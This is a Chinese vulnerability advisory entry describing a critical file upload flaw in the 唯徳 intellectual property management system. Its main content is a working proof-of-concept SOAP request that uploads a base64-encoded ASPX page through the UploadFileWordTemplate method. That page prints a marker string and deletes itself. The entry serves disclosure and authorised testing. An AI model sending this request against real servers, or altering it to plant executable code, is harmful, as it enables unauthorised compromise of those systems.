---
title: 唯徳知识产权管理系统 UploadFileWordTemplate 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 唯徳知识产权管理系统
published: '2024-09-14'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/16d1963a-8d96-440e-8728-34f0a332bde8
biupoc_url: https://poc.biu.life/ti/SA4zedtfEyIgNzQw3pu3wZ6KjNFGDohM_42m-DxsCipxBFf3eKaKpABeuHWz4o5yIuhq0c8EMlxymflqrT3QkegQ2BUoRpbb3Yz-9aBBShjAECRwMbKFeX1JxvyP_LPu_Rj2
references: []
---

# 唯徳知识产权管理系统 UploadFileWordTemplate 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SA4zedtfEyIgNzQw3pu3wZ6KjNFGDohM_42m-DxsCipxBFf3eKaKpABeuHWz4o5yIuhq0c8EMlxymflqrT3QkegQ2BUoRpbb3Yz-9aBBShjAECRwMbKFeX1JxvyP_LPu_Rj2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：唯徳知识产权管理系统
- **收录日期**：2024-09-14
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /AutoUpdate/WSFM.asmx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 609
Content-Type: text/xml; charset=utf-8
Soapaction: "http://tempuri.org/UploadFileWordTemplate"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:99.0) Gecko/20100101 Firefox/99.0

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <UploadFileWordTemplate xmlns="http://tempuri.org/">
      <fileByteArray>PCVAUGFnZSBMYW5ndWFnZT0iQyMiJT48JVJlc3BvbnNlLldyaXRlKCJwYm95am5ucmZpcG1wbHN1a2RlY3p1ZHNlZnhteXdlIik7U3lzdGVtLklPLkZpbGUuRGVsZXRlKFJlcXVlc3QuUGh5c2ljYWxQYXRoKTslPg==</fileByteArray>
      <remotePath>/TemplateFiles/yrqhhj.aspx</remotePath>
    </UploadFileWordTemplate>
  </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2024/2024_唯徳知识产权管理系统-uploadfilewordtemplate-文件上传漏洞.http`](../../pocs/2024/2024_唯徳知识产权管理系统-uploadfilewordtemplate-文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/16d1963a-8d96-440e-8728-34f0a332bde8
- 无
